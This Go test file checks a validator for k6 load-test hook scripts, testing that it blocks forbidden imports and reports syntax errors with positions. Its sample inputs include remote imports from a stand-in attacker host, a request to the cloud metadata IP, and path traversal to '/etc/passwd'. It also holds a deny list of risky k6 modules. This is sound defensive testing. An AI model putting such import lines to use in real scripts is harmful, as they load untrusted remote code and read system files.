package scriptcheck

import (
	"strings"
	"testing"
)

func TestCheckAcceptsNormalHooks(t *testing.T) {
	tests := []struct{ name, script string }{
		{"empty", ""},
		{"only comments", "// nothing here\n/* import x from 'https://evil.test/a.js' */\n"},
		{"all three hooks", "export function setup(ctx) { return { a: 1 }; }\nexport function beforeRequest(ctx) { return { vars: { n: ctx.iter } }; }\nexport function afterResponse(ctx, res) { ctx.check('ok', () => res.status === 200); }\n"},
		{"k6 modules", "import http from 'k6/http';\nimport { sleep } from 'k6';\nimport crypto from 'k6/crypto';\nimport { Counter } from 'k6/metrics';\nimport exec from 'k6/execution';\nexport function setup() { sleep(0); }\n"},
		{"websockets", "import ws from 'k6/experimental/websockets';\nexport function setup() {}\n"},
		{"modern syntax", "export const beforeRequest = async (ctx) => ({ ...{ a: 1 }, b: ctx?.data?.x ?? 'd' });\nclass A { #p = 1; get p() { return this.#p; } }\n"},
		{"import text inside a string", "const s = \"import x from 'https://evil.test/a.js'\";\nexport function setup() { return s; }\n"},
		{"import text inside a template", "const s = `require('https://evil.test/a.js')`;\nexport function setup() { return s; }\n"},
		{"a regex containing a quote does not hide anything or invent something", "const re = /'/;\nconst ok = re.test(\"it's\");\nexport function setup() { return ok; }\n"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if issues := Check(tt.script); len(issues) != 0 {
				t.Errorf("unexpected issues: %+v", issues)
			}
		})
	}
}

func TestCheckRejectsForbiddenImports(t *testing.T) {
	tests := []struct {
		name, script string
		line, col    int
		want         string
	}{
		{"remote https import", "import x from 'https://169.254.169.254/x.js';\nexport function setup() {}\n", 1, 15, "remote import"},
		{"remote http import", "import x from 'http://internal.test/x.js';\n", 1, 15, "remote import"},
		{"export from a remote module", "export * from 'https://evil.test/a.js';\n", 1, 15, "remote import"},
		{"side-effect import", "\n\nimport 'https://evil.test/a.js';\n", 3, 8, "remote import"},
		{"relative import", "import x from './secret.js';\n", 1, 15, "not allowed"},
		{"parent import", "import x from '../../etc/passwd';\n", 1, 15, "not allowed"},
		{"absolute path import", "import x from '/etc/hosts';\n", 1, 15, "not allowed"},
		{"k6 file system module", "import fs from 'k6/experimental/fs';\n", 1, 16, "not allowed"},
		{"k6 browser module", "import { browser } from 'k6/browser';\n", 1, 25, "not allowed"},
		{"k6 redis module", "import redis from 'k6/experimental/redis';\n", 1, 19, "not allowed"},
		{"k6 extension module", "import x from 'k6/x/exec';\n", 1, 15, "not allowed"},
		{"dynamic import", "export async function setup() { await import('https://evil.test/a.js'); }\n", 1, 46, "import("},
		{"require of a url", "const m = require('https://evil.test/a.js');\n", 1, 19, "require("},
		{"require of a k6 module", "const http = require('k6/http');\n", 1, 22, "require("},
		{"the forbidden import is on a later line", "import http from 'k6/http';\n// comment\nimport x from 'https://evil.test/a.js';\nexport function setup() {}\n", 3, 15, "remote import"},
		{"a regex with a quote before the import", "const re = /'/;\nimport x from 'https://evil.test/a.js';\nconst s = '/';\n", 2, 15, "remote import"},
		{"after a string containing import text", "const s = \"import 'k6'\";\nimport x from 'https://evil.test/a.js';\n", 2, 15, "remote import"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			issues := Check(tt.script)
			if len(issues) == 0 {
				t.Fatal("a forbidden import was accepted")
			}
			got := issues[0]
			if !strings.Contains(got.Message, tt.want) {
				t.Errorf("message = %q, want it to contain %q", got.Message, tt.want)
			}
			if got.Line != tt.line || got.Column != tt.col {
				t.Errorf("position = %d:%d, want %d:%d (%s)", got.Line, got.Column, tt.line, tt.col, got.Message)
			}
		})
	}
}

func TestCheckReportsSyntaxErrorsWithPositions(t *testing.T) {
	tests := []struct {
		name, script string
		line, col    int
	}{
		{"stray semicolon", "export function beforeRequest(ctx) {\n  return { x: ;\n}\n", 2, 15},
		{"unterminated string", "const s = 'abc;\nexport function setup() {}\n", 1, 16},
		{"missing brace", "export function setup() {\n  if (true) {\n}\n", 4, 1},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			issues := Check(tt.script)
			if len(issues) == 0 {
				t.Fatal("a syntax error was accepted")
			}
			if issues[0].Line != tt.line || issues[0].Column != tt.col {
				t.Errorf("position = %d:%d (%s), want %d:%d", issues[0].Line, issues[0].Column, issues[0].Message, tt.line, tt.col)
			}
		})
	}
}

func TestCheckBoundsTheNumberOfIssues(t *testing.T) {
	var b strings.Builder
	for range 40 {
		b.WriteString("import x from 'https://evil.test/a.js';\n")
	}
	if n := len(Check(b.String())); n == 0 || n > maxIssues {
		t.Errorf("reported %d issues, want 1..%d", n, maxIssues)
	}
}

func TestAllowedModulesAreKnownSafeOnes(t *testing.T) {
	for _, m := range AllowedModules {
		if m != "k6" && !strings.HasPrefix(m, "k6/") {
			t.Errorf("%q is not a k6 module", m)
		}
		for _, banned := range []string{"fs", "browser", "redis", "grpc", "x/"} {
			if strings.Contains(m, banned) {
				t.Errorf("%q gives access to something outside the target guard (%s)", m, banned)
			}
		}
	}
}

func TestCheckRunsNoUserCode(t *testing.T) {
	// A script that would loop forever or throw at start-up is only parsed.
	if issues := Check("while (true) {}\nthrow new Error('never runs');\n"); len(issues) != 0 {
		t.Errorf("unexpected issues: %+v", issues)
	}
}
